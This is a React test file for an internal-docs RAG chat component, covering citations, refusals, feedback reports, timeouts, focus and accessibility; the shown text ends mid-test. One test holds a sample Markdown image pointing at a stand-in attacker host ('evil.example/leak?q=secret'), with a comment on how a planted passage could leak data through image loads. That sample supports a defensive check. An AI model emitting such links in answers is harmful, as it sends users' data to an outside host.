import { act, fireEvent, render, screen, waitFor, within } from '@testing-library/react';
import { userEvent } from '@testing-library/user-event';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { RagClient } from '../../src/chat/client.js';
import { RAG_QUERY_TIMEOUT_MS } from '../../src/chat/errors.js';
import { AnswerView } from '../../src/chat/AnswerView.js';
import { RagChat } from '../../src/chat/RagChat.js';
import { GUARDRAIL_BLOCK_TEXT, type RagAnswer } from '../../src/chat/types.js';

interface RecordedCall {
  url: string;
  init: RequestInit | undefined;
}

const jsonResponse = (status: number, body: unknown): Response => {
  return new Response(JSON.stringify(body), {
    status,
    headers: { 'content-type': 'application/json' },
  });
};

const makeClient = (handler: (call: RecordedCall) => Response): { client: RagClient; calls: RecordedCall[] } => {
  const calls: RecordedCall[] = [];
  const fetchImpl = (async (input: RequestInfo | URL, init?: RequestInit) => {
    const call: RecordedCall = { url: String(input), init };
    calls.push(call);
    return handler(call);
  }) as typeof fetch;
  const client = new RagClient({ apiBaseUrl: () => 'https://api.example.com', fetchImpl });
  return { client, calls };
};

const groundedAnswer: RagAnswer = {
  answer: 'The sky is blue because of **Rayleigh scattering**.',
  citations: [
    {
      title: 'Sky FAQ',
      sourceUri: 'https://docs.example.com/sky',
    },
  ],
  refused: false,
  traceId: 'trace-grounded-1',
};

const refusalAnswer: RagAnswer = {
  answer: '',
  citations: [],
  refused: true,
  traceId: 'trace-refused-1',
};

/** A fetch that hangs until its signal fires, like a real request to a wedged backend. */
const hangingClient = (): { client: RagClient; signals: AbortSignal[] } => {
  const signals: AbortSignal[] = [];
  const fetchImpl = ((_input: RequestInfo | URL, init?: RequestInit) => {
    const signal = init?.signal;
    if (signal) signals.push(signal);
    return new Promise<Response>((_resolve, reject) => {
      if (!signal) return;
      if (signal.aborted) {
        reject(signal.reason);
        return;
      }
      signal.addEventListener('abort', () => reject(signal.reason), { once: true });
    });
  }) as typeof fetch;
  return { client: new RagClient({ apiBaseUrl: () => 'https://api.example.com', fetchImpl }), signals };
};

const typeAndSubmit = (question: string): void => {
  const textarea = screen.getByRole('textbox', { name: /ask a question/i });
  fireEvent.change(textarea, { target: { value: question } });
  fireEvent.submit(textarea.closest('form') as HTMLFormElement);
};

const askQuestion = async (question: string): Promise<void> => {
  const user = userEvent.setup();
  await user.type(screen.getByRole('textbox', { name: /ask a question/i }), question);
  await user.keyboard('{Enter}');
};

describe('<RagChat>', () => {
  it('renders a grounded answer with its citation after asking a question', async () => {
    const { client } = makeClient((call) =>
      call.url.endsWith('/query') ? jsonResponse(200, groundedAnswer) : jsonResponse(404, {}),
    );

    render(<RagChat client={client} />);
    await askQuestion('why is the sky blue?');

    expect(await screen.findByText(/Rayleigh scattering/)).toBeInTheDocument();
    expect(screen.getByRole('link', { name: 'Sky FAQ' })).toHaveAttribute('href', 'https://docs.example.com/sky');
  });

  it('shows the title "Outside what I can answer" for a guardrail block, in the refusal surface', async () => {
    const { client } = makeClient((call) =>
      call.url.endsWith('/query')
        ? jsonResponse(200, { ...refusalAnswer, answer: GUARDRAIL_BLOCK_TEXT })
        : jsonResponse(404, {}),
    );

    render(<RagChat client={client} />);
    await askQuestion('what is my colleague paid');

    expect(await screen.findByText('Outside what I can answer')).toBeInTheDocument();
    expect(screen.getByText(GUARDRAIL_BLOCK_TEXT)).toBeInTheDocument();
    expect(screen.queryByText(/couldn.t find an answer/i)).not.toBeInTheDocument();
    expect(document.querySelector('.rag-chat__refusal')).toBeInTheDocument();
  });

  it('renders a visually distinct refusal surface instead of a normal answer bubble', async () => {
    const { client } = makeClient((call) =>
      call.url.endsWith('/query') ? jsonResponse(200, refusalAnswer) : jsonResponse(404, {}),
    );

    render(<RagChat client={client} />);
    await askQuestion('something totally ungrounded');

    expect(await screen.findByText(/couldn.t find an answer/i)).toBeInTheDocument();
    // The refusal surface is a distinct container, not the normal answer bubble.
    expect(document.querySelector('.rag-chat__refusal')).toBeInTheDocument();
    expect(document.querySelector('.rag-chat__answer')).not.toBeInTheDocument();
  });

  it('reports a problem: down-vote with a comment calls submitFeedback with the right payload', async () => {
    const { client, calls } = makeClient((call) => {
      if (call.url.endsWith('/query')) return jsonResponse(200, groundedAnswer);
      if (call.url.endsWith('/feedback')) return jsonResponse(200, { ok: true });
      return jsonResponse(404, {});
    });

    render(<RagChat client={client} />);
    await askQuestion('why is the sky blue?');
    await screen.findByText(/Rayleigh scattering/);

    const user = userEvent.setup();
    await user.click(screen.getByRole('button', { name: /report a problem/i }));
    await user.type(screen.getByLabelText(/what went wrong/i), 'wrong citation');
    await user.click(screen.getByRole('button', { name: 'Send report' }));

    expect(await screen.findByText(/thanks.+reported/i)).toBeInTheDocument();

    const feedbackCall = calls.find((c) => c.url.endsWith('/feedback'));
    expect(feedbackCall).toBeDefined();
    expect(JSON.parse(String(feedbackCall?.init?.body))).toEqual({
      traceId: 'trace-grounded-1',
      verdict: 'down',
      comment: 'wrong citation',
    });
  });

  it('toggles the report form closed and reopens it with its draft unchanged', async () => {
    const { client } = makeClient(() => jsonResponse(200, { ok: true }));
    render(<AnswerView answer={groundedAnswer} client={client} />);
    const user = userEvent.setup();
    const report = screen.getByRole('button', { name: /report a problem/i });
    await user.click(report);
    await user.type(screen.getByLabelText(/what went wrong/i), 'Draft report');
    await user.click(report);
    expect(report).toHaveAttribute('aria-expanded', 'false');
    expect(screen.queryByLabelText(/what went wrong/i)).not.toBeInTheDocument();
    expect(report).toHaveFocus();
    await user.click(report);
    expect(screen.getByLabelText(/what went wrong/i)).toHaveValue('Draft report');
  });

  it('blocks feedback edits while sending and allows them again after a failed send', async () => {
    let finish: (response: Response) => void = () => undefined;
    const fetchImpl = (() =>
      new Promise<Response>((resolve) => {
        finish = resolve;
      })) as typeof fetch;
    const client = new RagClient({ apiBaseUrl: () => 'https://api.example.com', fetchImpl });
    render(<AnswerView answer={groundedAnswer} client={client} />);
    const user = userEvent.setup();
    const report = screen.getByRole('button', { name: /report a problem/i });
    await user.click(report);
    const comment = screen.getByLabelText(/what went wrong/i);
    const outdated = screen.getByRole('button', { name: 'Outdated' });
    const other = screen.getByRole('button', { name: 'Other' });
    await user.type(comment, 'Original comment');
    await user.click(outdated);
    const send = screen.getByRole('button', { name: 'Send report' });
    await user.click(send);
    expect(send).toHaveAttribute('aria-disabled', 'true');
    expect(send).toHaveFocus();
    expect(comment).toHaveAttribute('readonly');
    for (const chip of within(screen.getByRole('group', { name: /category/i })).getAllByRole('button')) {
      expect(chip).toHaveAttribute('aria-disabled', 'true');
    }
    await user.type(comment, ' edit');
    await user.click(other);
    await user.click(report);
    expect(comment).toHaveValue('Original comment');
    expect(outdated).toHaveAttribute('aria-pressed', 'true');
    expect(other).toHaveAttribute('aria-pressed', 'false');
    expect(report).toHaveAttribute('aria-expanded', 'true');
    await act(async () => finish(jsonResponse(500, { error: 'down', kind: 'serving/unexpected' })));
    expect(await screen.findByRole('alert')).toHaveTextContent("Couldn't submit feedback");
    expect(comment).not.toHaveAttribute('readonly');
    expect(other).toHaveAttribute('aria-disabled', 'false');
    await user.type(comment, ' edit');
    await user.click(other);
    expect(comment).toHaveValue('Original comment edit');
    expect(other).toHaveAttribute('aria-pressed', 'true');
  });

  it('reports a problem: the category is optional and lists the 4 owner labels', async () => {
    const { client } = makeClient((call) =>
      call.url.endsWith('/query') ? jsonResponse(200, groundedAnswer) : jsonResponse(200, { ok: true }),
    );

    render(<RagChat client={client} />);
    await askQuestion('why is the sky blue?');
    await screen.findByText(/Rayleigh scattering/);

    const user = userEvent.setup();
    await user.click(screen.getByRole('button', { name: /report a problem/i }));

    // 1-click category chips: toggle buttons in a labelled group, none chosen at first.
    const group = screen.getByRole('group', { name: /category/i });
    const chips = within(group).getAllByRole('button');
    expect(chips.map((c) => c.textContent)).toEqual(['Not factually correct', 'Outdated', 'Missing source', 'Other']);
    expect(chips.every((c) => c.getAttribute('aria-pressed') === 'false')).toBe(true);
    // A 2nd click on the chosen chip clears the choice: the category stays optional.
    await user.click(chips[1]!);
    expect(chips[1]).toHaveAttribute('aria-pressed', 'true');
    await user.click(chips[1]!);
    expect(chips[1]).toHaveAttribute('aria-pressed', 'false');
  });

  it('reports a problem: a chosen category goes into the feedback payload', async () => {
    const { client, calls } = makeClient((call) => {
      if (call.url.endsWith('/query')) return jsonResponse(200, groundedAnswer);
      return jsonResponse(200, { ok: true });
    });

    render(<RagChat client={client} />);
    await askQuestion('why is the sky blue?');
    await screen.findByText(/Rayleigh scattering/);

    const user = userEvent.setup();
    await user.click(screen.getByRole('button', { name: /report a problem/i }));
    await user.click(
      within(screen.getByRole('group', { name: /category/i })).getByRole('button', { name: 'Outdated' }),
    );
    await user.click(screen.getByRole('button', { name: 'Send report' }));

    expect(await screen.findByText(/thanks.+reported/i)).toBeInTheDocument();
    const feedbackCall = calls.find((c) => c.url.endsWith('/feedback'));
    expect(JSON.parse(String(feedbackCall?.init?.body))).toEqual({
      traceId: 'trace-grounded-1',
      verdict: 'down',
      category: 'outdated',
    });
  });

  it('reports a problem from the keyboard: Space picks a chip, focus is never lost after the confirmation', async () => {
    const { client, calls } = makeClient((call) =>
      call.url.endsWith('/query') ? jsonResponse(200, groundedAnswer) : jsonResponse(200, { ok: true }),
    );
    render(<RagChat client={client} />);
    await askQuestion('why is the sky blue?');
    await screen.findByText(/Rayleigh scattering/);

    const user = userEvent.setup();
    screen.getByRole('button', { name: /report a problem/i }).focus();
    await user.keyboard('{Enter}');
    within(screen.getByRole('group', { name: /category/i }))
      .getByRole('button', { name: 'Outdated' })
      .focus();
    await user.keyboard(' ');
    expect(screen.getByRole('button', { name: 'Outdated' })).toHaveAttribute('aria-pressed', 'true');
    screen.getByRole('button', { name: 'Send report' }).focus();
    await user.keyboard('{Enter}');

    const thanks = await screen.findByText(/thanks.+reported/i);
    // The focused button is gone; focus moves to the confirmation, not to the page body.
    expect(document.activeElement).toBe(thanks);
    expect(JSON.parse(String(calls.find((c) => c.url.endsWith('/feedback'))?.init?.body))).toEqual({
      traceId: 'trace-grounded-1',
      verdict: 'down',
      category: 'outdated',
    });
  });

  // Cancel unmounts the focused button: focus goes back to the button that opened the form.
  it('reports a problem from the keyboard: Cancel puts focus on the report button', async () => {
    const { client } = makeClient((call) =>
      call.url.endsWith('/query') ? jsonResponse(200, groundedAnswer) : jsonResponse(200, { ok: true }),
    );
    render(<RagChat client={client} />);
    await askQuestion('why is the sky blue?');
    await screen.findByText(/Rayleigh scattering/);

    const user = userEvent.setup();
    const reportButton = screen.getByRole('button', { name: 'Report a problem with this answer' });
    reportButton.focus();
    await user.keyboard('{Enter}');
    screen.getByRole('button', { name: 'Cancel' }).focus();
    await user.keyboard('{Enter}');

    expect(screen.queryByRole('button', { name: 'Cancel' })).not.toBeInTheDocument();
    expect(document.activeElement).toBe(reportButton);
  });

  // On a narrow panel the form can open below the visible part of the thread (seen at 360 px).
  it('scrolls the report form into view when it opens', async () => {
    const { client } = makeClient((call) =>
      call.url.endsWith('/query') ? jsonResponse(200, groundedAnswer) : jsonResponse(200, { ok: true }),
    );
    const scrolled: Element[] = [];
    const scrollIntoView = vi.fn(function (this: Element) {
      scrolled.push(this);
    });
    Element.prototype.scrollIntoView = scrollIntoView;
    try {
      render(<RagChat client={client} />);
      await askQuestion('why is the sky blue?');
      await screen.findByText(/Rayleigh scattering/);
      scrolled.length = 0;

      await userEvent.setup().click(screen.getByRole('button', { name: 'Report a problem with this answer' }));

      const form = screen.getByRole('button', { name: 'Send report' }).closest('form');
      expect(scrolled).toContain(form);
      expect(scrollIntoView).toHaveBeenLastCalledWith({ block: 'nearest' });
    } finally {
      delete (Element.prototype as { scrollIntoView?: unknown }).scrollIntoView;
    }
  });

  // A `disabled` button drops focus to the page body in a browser; `aria-disabled` keeps it, so a
  // failed send leaves focus on "Send report", ready for a retry, while the alert reads the error.
  it('keeps focus on "Send report" while sending and after a failed send', async () => {
    let failFeedback: (response: Response) => void = () => undefined;
    const fetchImpl = (async (input: RequestInfo | URL) => {
      if (String(input).endsWith('/query')) return jsonResponse(200, groundedAnswer);
      return new Promise<Response>((resolve) => {
        failFeedback = resolve;
      });
    }) as typeof fetch;
    const client = new RagClient({ apiBaseUrl: () => 'https://api.example.com', fetchImpl });
    render(<RagChat client={client} />);
    await askQuestion('why is the sky blue?');
    await screen.findByText(/Rayleigh scattering/);

    const user = userEvent.setup();
    screen.getByRole('button', { name: 'Report a problem with this answer' }).focus();
    await user.keyboard('{Enter}');
    const send = screen.getByRole('button', { name: 'Send report' });
    send.focus();
    await user.keyboard('{Enter}');

    expect(send).not.toBeDisabled();
    expect(send).toHaveAttribute('aria-disabled', 'true');
    expect(document.activeElement).toBe(send);

    await act(async () => failFeedback(jsonResponse(500, { error: 'down', kind: 'serving/unexpected' })));
    expect(await screen.findByRole('alert')).toHaveTextContent("Couldn't submit feedback");
    expect(document.activeElement).toBe(send);
    expect(send).toHaveAttribute('aria-disabled', 'false');
  });

  it('reports a problem: thumbs-up submits verdict "up" immediately', async () => {
    const { client, calls } = makeClient((call) => {
      if (call.url.endsWith('/query')) return jsonResponse(200, groundedAnswer);
      if (call.url.endsWith('/feedback')) return jsonResponse(200, { ok: true });
      return jsonResponse(404, {});
    });

    render(<RagChat client={client} />);
    await askQuestion('why is the sky blue?');
    await screen.findByText(/Rayleigh scattering/);

    const user = userEvent.setup();
    await user.click(screen.getByRole('button', { name: /this answer was helpful/i }));

    expect(await screen.findByText(/thanks.+reported/i)).toBeInTheDocument();
    const feedbackCall = calls.find((c) => c.url.endsWith('/feedback'));
    expect(JSON.parse(String(feedbackCall?.init?.body))).toEqual({
      traceId: 'trace-grounded-1',
      verdict: 'up',
    });
  });

  // The confirmation takes focus once, when it appears; typing later must not pull focus back to it.
  it('keeps focus in the question box while typing after a feedback is sent', async () => {
    const { client } = makeClient((call) =>
      call.url.endsWith('/query') ? jsonResponse(200, groundedAnswer) : jsonResponse(200, { ok: true }),
    );
    render(<RagChat client={client} />);
    await askQuestion('why is the sky blue?');
    await screen.findByText(/Rayleigh scattering/);

    const user = userEvent.setup();
    await user.click(screen.getByRole('button', { name: /this answer was helpful/i }));
    await screen.findByText(/thanks.+reported/i);

    const input = screen.getByLabelText('Ask a question') as HTMLTextAreaElement;
    await user.click(input);
    await user.type(input, 'ab');
    expect(input.value).toBe('ab');
    expect(document.activeElement).toBe(input);
  });
});

/**
 * The user-visible half of the abort rules: a Stop control while loading, and copy that says
 * whether the request timed out or was cancelled.
 */
describe('<RagChat> when a request does not come back', () => {
  afterEach(() => {
    vi.useRealTimers();
  });

  it('gives up at the deadline and explains that it timed out', async () => {
    vi.useFakeTimers();
    const { client } = hangingClient();
    render(<RagChat client={client} />);

    act(() => typeAndSubmit('why is the sky blue?'));
    // While a question is in flight, the send button is the Stop button.
    expect(screen.getByRole('button', { name: 'Stop' })).toBeInTheDocument();
    expect(screen.queryByRole('button', { name: 'Ask' })).not.toBeInTheDocument();

    await act(async () => {
      await vi.advanceTimersByTimeAsync(RAG_QUERY_TIMEOUT_MS);
      // Let the aborted request walk the rest of its promise chain into React state.
      for (let i = 0; i < 20; i += 1) await Promise.resolve();
    });

    const alert = screen.getByRole('alert');
    expect(alert).toHaveTextContent(/no response after/i);
    expect(alert).toHaveTextContent(/35 seconds/);
    // The form is usable again, rather than stuck disabled.
    expect(screen.getByRole('button', { name: 'Ask' })).toBeEnabled();
  });

  it('offers a stop control while loading and reports a cancellation as a cancellation', async () => {
    const { client, signals } = hangingClient();
    render(<RagChat client={client} />);

    act(() => typeAndSubmit('why is the sky blue?'));
    await waitFor(() => expect(signals).toHaveLength(1));

    fireEvent.click(screen.getByRole('button', { name: /stop/i }));

    const alert = await screen.findByRole('alert');
    expect(alert).toHaveTextContent(/cancel/i);
    expect(alert).not.toHaveTextContent(/no response after/i);
    expect(screen.getByRole('button', { name: 'Ask' })).toBeEnabled();
  });

  it('shows no stop control when nothing is in flight', () => {
    const { client } = makeClient(() => jsonResponse(200, groundedAnswer));
    render(<RagChat client={client} />);
    expect(screen.queryByRole('button', { name: /stop/i })).not.toBeInTheDocument();
  });

  it('aborts the in-flight request when the page navigates away mid-query', async () => {
    const { client, signals } = hangingClient();
    const { unmount } = render(<RagChat client={client} />);

    act(() => typeAndSubmit('why is the sky blue?'));
    await waitFor(() => expect(signals).toHaveLength(1));
    expect(signals[0]?.aborted).toBe(false);

    unmount();

    expect(signals[0]?.aborted).toBe(true);
  });
});

// Input properties a keyboard or screen-reader user can feel.
describe('RagChat: input handling a keyboard or screen-reader user depends on', () => {
  // jsdom has no `CSS.supports`, like a browser without `field-sizing: content`: the box grows by script.
  it('grows the question box to its content when CSS cannot, and shrinks it back after a send', async () => {
    const { client } = makeClient((call) =>
      call.url.endsWith('/query') ? jsonResponse(200, groundedAnswer) : jsonResponse(404, {}),
    );
    render(<RagChat client={client} />);
    const input = screen.getByRole('textbox', { name: /ask a question/i }) as HTMLTextAreaElement;
    // jsdom does no layout: the content height is the line count times 20 px.
    Object.defineProperty(input, 'scrollHeight', { get: () => input.value.split('\n').length * 20 });

    const user = userEvent.setup();
    await user.type(input, 'line one{Shift>}{Enter}{/Shift}line two');
    expect(input.style.height).toBe('40px');

    await user.keyboard('{Enter}');
    await screen.findByText(/Rayleigh scattering/);
    expect(input.style.height).toBe('20px');
  });

  it('does not submit when Enter confirms an IME candidate', async () => {
    const { client, calls } = makeClient(() => jsonResponse(200, groundedAnswer));
    render(<RagChat client={client} />);
    const input = screen.getByLabelText('Ask a question');

    await userEvent.type(input, 'ログイン');
    // The IME's own Enter. Without `isComposing` it would submit a half-typed question and spend
    // a daily-cap unit.
    fireEvent.keyDown(input, { key: 'Enter', isComposing: true });
    // Flush microtasks first. `ask()` reaches fetch asynchronously, so asserting the absence of a
    // call synchronously here passes whether or not the guard exists.
    await act(async () => {
      await Promise.resolve();
    });
    expect(calls, 'an IME confirmation is not a question').toHaveLength(0);

    // The same key, once composition has ended, must still submit - so the guard cannot be
    // "fixed" by simply never submitting on Enter.
    fireEvent.keyDown(input, { key: 'Enter' });
    await waitFor(() => expect(calls).toHaveLength(1));
  });

  // Owner decision: the box empties on send and the question shows as the pending bubble; after a
  // failure (error, timeout, Stop) the question comes back, so 1 press sends it again.
  it('empties the question box on send, keeps focus in it, and gives the question back after a Stop', async () => {
    const { client } = hangingClient();
    render(<RagChat client={client} />);
    const input = screen.getByLabelText('Ask a question') as HTMLTextAreaElement;
    const user = userEvent.setup();

    await user.type(input, 'how do I roll back a deploy?');
    await user.keyboard('{Enter}');

    // `disabled` would drop focus to <body> while the request runs; `readOnly` keeps it.
    await waitFor(() => expect(input.readOnly).toBe(true));
    expect(input.disabled, 'a disabled field cannot hold focus').toBe(false);
    expect(document.activeElement).toBe(input);
    expect(input.value).toBe('');
    expect(document.querySelector('.rag-chat__question')).toHaveTextContent('how do I roll back a deploy?');

    await user.click(screen.getByRole('button', { name: 'Stop' }));

    expect(await screen.findByRole('alert')).toHaveTextContent(/cancel/i);
    expect(input.value).toBe('how do I roll back a deploy?');
  });

  it('gives the question back after a timeout', async () => {
    vi.useFakeTimers();
    try {
      const { client } = hangingClient();
      render(<RagChat client={client} />);
      const input = screen.getByLabelText('Ask a question') as HTMLTextAreaElement;

      act(() => typeAndSubmit('how do I roll back a deploy?'));
      expect(input.value).toBe('');

      await act(async () => {
        await vi.advanceTimersByTimeAsync(RAG_QUERY_TIMEOUT_MS);
        for (let i = 0; i < 20; i += 1) await Promise.resolve();
      });

      expect(screen.getByRole('alert')).toHaveTextContent(/no response after/i);
      expect(input.value).toBe('how do I roll back a deploy?');
    } finally {
      vi.useRealTimers();
    }
  });

  it('keeps the question box empty after an answer', async () => {
    const { client } = makeClient(() => jsonResponse(200, groundedAnswer));
    render(<RagChat client={client} />);
    await askQuestion('why is the sky blue?');
    await screen.findByText(/Rayleigh scattering/);
    expect((screen.getByLabelText('Ask a question') as HTMLTextAreaElement).value).toBe('');
  });

  // Send and Stop replace each other, so the focused button unmounts; focus must go back to the box.
  it('keeps focus in the question box after a click on send and a click on Stop', async () => {
    const { client } = hangingClient();
    render(<RagChat client={client} />);
    const input = screen.getByLabelText('Ask a question');
    const user = userEvent.setup();

    await user.type(input, 'why is the sky blue?');
    await user.click(screen.getByRole('button', { name: 'Ask' }));
    await screen.findByRole('button', { name: 'Stop' });
    expect(document.activeElement).toBe(input);

    await user.click(screen.getByRole('button', { name: 'Stop' }));
    await screen.findByRole('alert');
    expect(document.activeElement).toBe(input);
  });

  it('keeps focus in the question box when send and Stop are activated from the keyboard', async () => {
    const { client } = hangingClient();
    render(<RagChat client={client} />);
    const input = screen.getByLabelText('Ask a question');
    const user = userEvent.setup();

    await user.type(input, 'why is the sky blue?');
    await user.tab();
    expect(document.activeElement).toBe(screen.getByRole('button', { name: 'Ask' }));
    await user.keyboard('{Enter}');
    await screen.findByRole('button', { name: 'Stop' });
    expect(document.activeElement).toBe(input);

    await user.tab();
    expect(document.activeElement).toBe(screen.getByRole('button', { name: 'Stop' }));
    await user.keyboard('{Enter}');
    await screen.findByRole('alert');
    expect(document.activeElement).toBe(input);
  });

  it('shows the updated date beside a source that has one, and nothing for one without', async () => {
    const seconds = Date.UTC(2026, 10, 20, 12) / 1000;
    const { client } = makeClient(() =>
      jsonResponse(200, {
        ...groundedAnswer,
        answer: 'Blue [1] red [2].',
        citations: [
          { title: 'Sky FAQ', sourceUri: 'https://docs.example.com/sky', modifiedAt: seconds },
          { title: 'Sea FAQ', sourceUri: 'https://docs.example.com/sea' },
        ],
      }),
    );
    render(<RagChat client={client} />);
    await askQuestion('why is the sky blue?');
    await screen.findByRole('link', { name: 'Sky FAQ' });
    expect(screen.getAllByText(/^updated /)).toHaveLength(1);
  });

  it('tabs through an answer in reading order: markers, sources, copy, thumbs-up, thumbs-down', async () => {
    const { client } = makeClient(() =>
      jsonResponse(200, {
        ...groundedAnswer,
        answer: 'Blue light scatters [1] and so does red [2].',
        citations: [
          { title: 'Sky FAQ', sourceUri: 'https://docs.example.com/sky' },
          { title: 'Sea FAQ', sourceUri: 'https://docs.example.com/sea' },
        ],
      }),
    );
    render(<RagChat client={client} />);
    await askQuestion('why is the sky blue?');
    const first = await screen.findByRole('link', { name: 'Source 1' });

    const user = userEvent.setup();
    first.focus();
    const order = [document.activeElement];
    for (let i = 0; i < 6; i += 1) {
      await user.tab();
      order.push(document.activeElement);
    }
    expect(order.map((el) => el?.getAttribute('aria-label') ?? el?.textContent)).toEqual([
      'Source 1',
      'Source 2',
      'Sky FAQ',
      'Sea FAQ',
      'Copy answer',
      'This answer was helpful',
      'Report a problem with this answer',
    ]);
  });

  it('numbers each citation for a screen reader without adding a dead tab stop', async () => {
    const { client } = makeClient(() => jsonResponse(200, groundedAnswer));
    render(<RagChat client={client} />);
    const input = screen.getByLabelText('Ask a question');
    await userEvent.type(input, 'why is the sky blue?');
    fireEvent.keyDown(input, { key: 'Enter' });
    await screen.findByText(/Rayleigh scattering/);

    // A marker button would add a focusable stop that does nothing when activated.
    for (const button of screen.getAllByRole('button')) {
      expect(button.className, 'the citation marker must not be a button').not.toContain('citation-marker');
    }
    // Still announced, though: the answer cites sources as [1], so hiding the number would leave
    // a screen-reader user unable to map a claim to its source.
    const marker = document.querySelector('.rag-chat__citation-marker');
    expect(marker, 'the number is still rendered').not.toBeNull();
    expect(marker?.getAttribute('aria-hidden'), 'not interactive is not the same as not readable').toBeNull();
    expect(marker?.textContent?.trim()).toBe('1');
  });
});

describe('<RagChat> chat layout', () => {
  // The thread holds its own status and alert regions; a live thread around them reads each twice.
  // A new turn is announced instead by 1 short line in a status region outside the thread.
  it('announces a new answer once, in 1 status line outside the thread, not a live thread', async () => {
    const { client } = makeClient((call) =>
      call.url.endsWith('/query') ? jsonResponse(200, groundedAnswer) : jsonResponse(404, {}),
    );
    const { container } = render(<RagChat client={client} />);
    const thread = container.querySelector('.rag-chat__result') as HTMLElement;
    expect(thread).not.toHaveAttribute('aria-live');

    await askQuestion('why is the sky blue?');
    await screen.findByText(/Rayleigh scattering/);

    const announcer = container.querySelector('.rag-chat__announcer') as HTMLElement;
    expect(announcer).toHaveAttribute('role', 'status');
    expect(thread.contains(announcer)).toBe(false);
    expect(announcer).toHaveTextContent(/^Answer ready$/);
  });

  it('announces a refusal as "No answer found", and the refusal box is not a second status region', async () => {
    const { client } = makeClient((call) =>
      call.url.endsWith('/query') ? jsonResponse(200, refusalAnswer) : jsonResponse(404, {}),
    );
    const { container } = render(<RagChat client={client} />);
    await askQuestion('something totally ungrounded');
    await screen.findByText(/couldn.t find an answer/i);

    expect(container.querySelector('.rag-chat__announcer')).toHaveTextContent(/^No answer found$/);
    expect(container.querySelector('.rag-chat__refusal')).not.toHaveAttribute('role');
  });

  it('shows an empty state with no example questions before the first question', () => {
    const { client } = makeClient(() => jsonResponse(200, groundedAnswer));
    render(<RagChat client={client} />);
    expect(screen.getByText('Ask a question about the internal docs')).toBeInTheDocument();
    expect(document.querySelector('.rag-chat__empty')?.querySelectorAll('button')).toHaveLength(0);
  });

  it('puts the thread above the question box and the question in its own bubble', async () => {
    const { client } = makeClient(() => jsonResponse(200, groundedAnswer));
    render(<RagChat client={client} />);
    await askQuestion('why is the sky blue?');
    await screen.findByText(/Rayleigh scattering/);
    expect(screen.queryByText('Ask a question about the internal docs')).not.toBeInTheDocument();
    const thread = document.querySelector('.rag-chat__result')!;
    const form = document.querySelector('.rag-chat__form')!;
    expect(thread.compareDocumentPosition(form) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy();
    expect(document.querySelector('.rag-chat__question')).toHaveTextContent('why is the sky blue?');
  });

  it('links a [n] marker in the answer text to source n', async () => {
    const { client } = makeClient(() =>
      jsonResponse(200, { ...groundedAnswer, answer: 'Blue light scatters more [1].' }),
    );
    render(<RagChat client={client} />);
    await askQuestion('why is the sky blue?');
    const marker = await screen.findByRole('link', { name: 'Source 1' });
    expect(marker).toHaveTextContent('1');
    expect(marker).toHaveAttribute('href', 'https://docs.example.com/sky');
    expect(marker).toHaveAttribute('target', '_blank');
  });

  // A raw space would end the Markdown link early, so the marker would stay text.
  // An image in the answer would load at once, with no click, so a planted passage could make the
  // browser send data to another host. The chat draws no images.
  it('draws no image from Markdown in the answer', async () => {
    const { client } = makeClient(() =>
      jsonResponse(200, {
        ...groundedAnswer,
        answer: 'Rotate the key [1]. ![status](https://evil.example/leak?q=secret)',
      }),
    );
    render(<RagChat client={client} />);
    await askQuestion('how do I rotate the key?');
    await screen.findByText(/Rotate the key/);
    expect(document.querySelector('.rag-chat__result img')).toBeNull();
    expect(screen.queryByRole('img', { name: 'status' })).not.toBeInTheDocument();
  });

  it('copies the answer text', async () => {
    const { client } = makeClient(() => jsonResponse(200, groundedAnswer));
    render(<RagChat client={client} />);
    await askQuestion('why is the sky blue?');
    await screen.findByText(/Rayleigh scattering/);
    // user-event puts a clipboard stub on navigator; read it back.
    const user = userEvent.setup();
    await user.click(screen.getByRole('button', { name: 'Copy answer' }));
    expect(await navigator.clipboard.readText()).toBe(groundedAnswer.answer);
    expect(await screen.findByRole('button', { name: 'Copied' })).toBeInTheDocument();
    // A changed button name is not read out by itself: a status line says it.
    expect(document.querySelector('.rag-chat__copy-status')).toHaveAttribute('role', 'status');
    expect(document.querySelector('.rag-chat__copy-status')).toHaveTextContent(/^Copied$/);
  });

  // On plain http there is no `navigator.clipboard`: a copy button there would do nothing.
  it('shows no copy button when the clipboard API is missing', async () => {
    const { client } = makeClient(() => jsonResponse(200, groundedAnswer));
    render(<RagChat client={client} />);
    // user-event installs its clipboard stub in setup(); remove it after that.
    const user = userEvent.setup();
    const original = Object.getOwnPropertyDescriptor(navigator, 'clipboard');
    Object.defineProperty(navigator, 'clipboard', { value: undefined, configurable: true });
    try {
      await user.type(screen.getByRole('textbox', { name: /ask a question/i }), 'why is the sky blue?');
      await user.keyboard('{Enter}');
      await screen.findByText(/Rayleigh scattering/);
      expect(screen.queryByRole('button', { name: 'Copy answer' })).not.toBeInTheDocument();
    } finally {
      if (original) Object.defineProperty(navigator, 'clipboard', original);
      else delete (navigator as { clipboard?: unknown }).clipboard;
    }
  });

  // While loading, the pending bubble at the bottom stays in view. A long answer is read from its
  // start, so a new turn scrolls its top, not its end, to the top of the thread.
  it('keeps the pending question in view, then scrolls the top of the new turn to the top of the thread', async () => {
    let respond: (response: Response) => void = () => undefined;
    const fetchImpl = (() =>
      new Promise<Response>((resolve) => {
        respond = resolve;
      })) as typeof fetch;
    const client = new RagClient({ apiBaseUrl: () => 'https://api.example.com', fetchImpl });
    render(<RagChat client={client} />);
    const thread = document.querySelector<HTMLElement>('.rag-chat__result')!;
    Object.defineProperty(thread, 'scrollHeight', { configurable: true, value: 640 });
    // Layout jsdom lacks: the thread starts 100 px down the page; the newest turn starts 250 px into
    // the thread's content, so on screen it moves up as the thread scrolls down.
    const TURN_OFFSET = 250;
    vi.spyOn(HTMLElement.prototype, 'getBoundingClientRect').mockImplementation(function (this: HTMLElement) {
      const top = this === thread ? 100 : 100 + TURN_OFFSET - thread.scrollTop;
      return { top, bottom: top, left: 0, right: 0, width: 0, height: 0, x: 0, y: top, toJSON: () => ({}) };
    });

    try {
      await askQuestion('why is the sky blue?');
      await screen.findByRole('button', { name: 'Stop' });
      expect(thread.scrollTop).toBe(640);

      await act(async () => respond(jsonResponse(200, groundedAnswer)));
      await screen.findByText(/Rayleigh scattering/);
      expect(thread.scrollTop).toBe(TURN_OFFSET);
    } finally {
      vi.restoreAllMocks();
    }
  });

  it('says "Copy failed" when the clipboard refuses', async () => {
    const { client } = makeClient(() => jsonResponse(404, {}));
    const original = Object.getOwnPropertyDescriptor(navigator, 'clipboard');
    const writeText = vi.fn().mockRejectedValue(new Error('denied'));
